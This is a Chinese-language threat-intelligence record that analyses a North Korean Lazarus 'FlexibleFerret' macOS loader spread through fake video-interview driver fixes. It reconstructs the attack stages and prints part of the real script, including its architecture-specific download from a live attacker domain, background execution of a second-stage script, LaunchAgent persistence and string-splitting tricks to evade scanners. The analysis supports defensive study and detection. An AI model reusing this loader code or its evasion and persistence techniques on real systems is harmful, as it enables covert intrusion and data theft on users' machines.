# [sample] 朝鲜 Lazarus FlexibleFerret 伪造视频驱动修复脚本 macpatch.sh（双架构分流与字符串拼接 LaunchAgent 持久化实样）

* **攻击类型**：APT 定向社工投递（Contagious Interview 假视频面试报错诱导执行 Bash 装载器、双架构分流下载与混淆 LaunchAgent 持久化）
* **活跃时间与地区**：2025-02-01（首次捕获/归档） · 归属朝鲜 Lazarus 组织 `Contagious Interview` 行动序列（面向软件工程师与开发者群体定向投递；本单包静态实样未披露具体受害地区、发案数量与感染量）
* **涉事软件与样本**：核心脚本载荷 `macpatch.sh`（2,198 字节，无签名纯文本 Bash 脚本）；原始归档 `FlexibleFerret.zip`（SHA-256：`2f210054cdd4612d8c9240b54410b1ec5555db291b88897e9b02b192ac71e27e`）；伪装驱动包与释放组件 `/var/tmp/CDrivers.zip`、`/var/tmp/CDrivers/drivfixer.sh`、`/var/tmp/CDrivers/MediaPatcher.APP`（脚本第 71 行注释另留有 `ChromeUpdateAlert.APP_9990as7t` 命名痕迹）；持久化配置 `~/Library/LaunchAgents/com.driver9990as7tpatch.plist`（Label：`com.webcam`）；载荷分发 URL `https://app.zynoracreative.com/updrv8/drv-Arm64.patch`、`https://app.zynoracreative.com/updrv8/drv-Intel.patch`；恶意家族 `FlexibleFerret (Lazarus)`；核心样本 SHA-256：`4faf567238e22a6217270c550aa9437141e693eb28bbf460c9996071fda0ab05`；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/FlexibleFerret_(Lazarus)_4faf567238e2_FlexibleFerret.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/FlexibleFerret_(Lazarus)_4faf567238e22a62.sh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假视频面试场景触发驱动故障诱饵与脚本投递

* **行为序列与强迫交互**：
  1. 在朝鲜 Lazarus 组织 `Contagious Interview` 假招聘面试行动中，攻击者以在线视频面试期间遇到摄像头或音视频驱动故障为由，引导 macOS 应聘者下载并运行伪装为媒体驱动修复工具的部署脚本 `macpatch.sh`（归档于 `FlexibleFerret.zip`）。
  2. 该 2,198 字节实样为纯 Bash 文本装载器，不包含本地图形弹窗或前端网页代码，完整诱骗文案位于上游假面试站点及后续二阶段载荷中。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：基于 CPU 架构定向拉取伪装补丁包并解包执行

* **行为序列与强迫交互**：
  1. `macpatch.sh` 启动后首先执行 `case $(uname -m)` 检测宿主 CPU 架构：若为 `arm64`（Apple Silicon），选定下载地址 `https://app.zynoracreative.com/updrv8/drv-Arm64.patch`；若为 `x86_64`（Intel），选定下载地址 `https://app.zynoracreative.com/updrv8/drv-Intel.patch`；其他架构直接退出（`exit 1`）。
  2. 脚本调用 `mkdir -p "/var/tmp/CDrivers"` 创建隐藏工作目录，随后通过 `curl -s -o "/var/tmp/CDrivers.zip" "$ZIP_URL"` 将扩展名伪装为 `.patch` 的远端归档拉取至 `/var/tmp/CDrivers.zip`。
  3. 下载成功后立即执行 `unzip -o -qq "/var/tmp/CDrivers.zip" -d "/var/tmp/CDrivers"` 静默解包，校验 `/var/tmp/CDrivers/drivfixer.sh` 存在后赋予可执行权限（`chmod +x`），并在后台拉起执行（`"/var/tmp/CDrivers/drivfixer.sh" &`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：字符串拼接混淆写入 LaunchAgent 实现常驻

* **行为序列与强迫交互**：
  1. 后台拉起二阶段脚本后，装载器执行 `mkdir -p ~/Library/LaunchAgents`，使用 `cat` 向 `~/Library/LaunchAgents/com.driver9990as7tpatch.plist` 写入 LaunchAgent 配置文件，将服务 `Label` 伪装为 `com.webcam`，`ProgramArguments` 指向 `/var/tmp/CDrivers/drivfixer.sh`。
  2. 脚本为 `plist` 文件赋予 `chmod 644` 权限，并通过 `launchctl list | grep -q "com.webcam"` 检查服务状态，若尚未注册则调用 `launchctl load` 立即激活持久化驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：拉起伪装应用并清理下载痕迹

* **行为序列与强迫交互**：
  1. 完成持久化注册后，若 `/var/tmp/CDrivers/MediaPatcher.APP` 目录存在，脚本调用 `open "/var/tmp/CDrivers/MediaPatcher.APP" &` 启动伪装的媒体驱动修复应用，用于维持修复/更新界面假象或进一步执行恶意逻辑。
  2. 末尾调用 `cleanup()` 函数执行 `rm -rf "/var/tmp/CDrivers.zip"` 删除初始下载归档包以削弱取证留痕。二阶段组件 `drivfixer.sh` 与 `MediaPatcher.APP` 的内部具体弹窗与外传实现未包含在本单包 Bash 文本实样内。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **完整本地脚本静态分析（`FlexibleFerret_macpatch.sh`，SHA-256 `4faf5672...`，2,198 字节，共 77 行）**：

```bash
#!/bin/bash

ZIP_URL_ARM64_9990as7t="https://app.zynoracreative.com/updrv8/drv-Arm64.patch"
ZIP_URL_INTEL_9990as7t="https://app.zynoracreative.com/updrv8/drv-Intel.patch"
ZIP_FILE_9990as7t="/var/tmp/CDrivers.zip"                        
WORK_DIR_9990as7t="/var/tmp/CDrivers"                            
EXECUTABLE_9990as7t="drivfixer.sh"                         
APP_9990as7t="MediaPatcher.APP"                       
PLIST_FILE_9990as7t=~/Library/LaunchAgents/com.driver9990as7tpatch.plist
ACTION1_9990as7t="<key>RunAt""Load</key>"
ACTION2_9990as7t="<key>KeepA""live</key>"

# Determine CPU architecture
case $(uname -m) in
    arm64) ZIP_URL=$ZIP_URL_ARM64_9990as7t ;;
    x86_64) ZIP_URL=$ZIP_URL_INTEL_9990as7t ;;
    *) exit 1 ;;  # Exit for unsupported architectures
esac
...
# Step 4: Register the service
mkdir -p ~/Library/LaunchAgents

cat > "$PLIST_FILE_9990as7t" <<EOL
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//APP_9990as7tle//DTD PLIST 1.0//EN" "http://www.APP_9990as7tle.com/DTDs/PropertyList-1.0.dtd">
<plist version="2.0">
<dict>
    <key>Label</key>
    <string>com.webcam</string>
    <key>ProgramArguments</key>
    <array>
        <string>$WORK_DIR_9990as7t/$EXECUTABLE_9990as7t</string>
    </array>
    ${ACTION1_9990as7t}
    <true/>
    ${ACTION2_9990as7t}
    <false/>
</dict>
</plist>
EOL
```

* **静态对抗技术特征**：
  * **Plist 敏感键双引号切片混淆**：在变量定义中将高敏感键拆写为 `ACTION1_9990as7t="<key>RunAt""Load</key>"` 与 `ACTION2_9990as7t="<key>KeepA""live</key>"`，并混入随机后缀 `_9990as7t` 甚至修改 DTD 标识为 `APP_9990as7tle`，规避基于明文 `RunAtLoad` / `KeepAlive` / `apple.com/DTDs` 的传统 YARA 与正则扫描；写入文件时由 Shell 拼接还原为标准 XML 键。
  * **双架构精准分流与扩展名伪装**：借助 `uname -m` 区分 `arm64` 与 `x86_64`，并将远端 ZIP 压缩包后缀伪装为 `.patch`（`drv-Arm64.patch` / `drv-Intel.patch`），落地 `/var/tmp/CDrivers.zip` 解包后立即调用 `cleanup()` 销毁原始压缩包。
  * **多主题模板化复用痕迹**：脚本第 71 行注释遗留 `# Step 5: Run ChromeUpdateAlert.APP_9990as7t`，而实际变量指向 `MediaPatcher.APP`，反映攻击者在同一装载器模板上按“浏览器更新”或“媒体驱动修复”不同话术场景快速替换载荷。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本档案基于 Objective-See 本地归档实样与静态逆向整理，关联父级事件档案：`[APT] FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密.md`）
* **真实下载样本**：
  * 来源池：Objective-See 公开恶意样本归档库（本地归档 `FlexibleFerret.zip`，SHA-256：`2f210054cdd4612d8c9240b54410b1ec5555db291b88897e9b02b192ac71e27e`）
  * 核心脚本 SHA-256：`4faf567238e22a6217270c550aa9437141e693eb28bbf460c9996071fda0ab05`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/FlexibleFerret_(Lazarus)_4faf567238e2_FlexibleFerret.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/FlexibleFerret_(Lazarus)_4faf567238e22a62.sh`
  * 语料库离线归档路径：[FlexibleFerret_macpatch.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/4faf567238e22a62/FlexibleFerret_macpatch.sh)
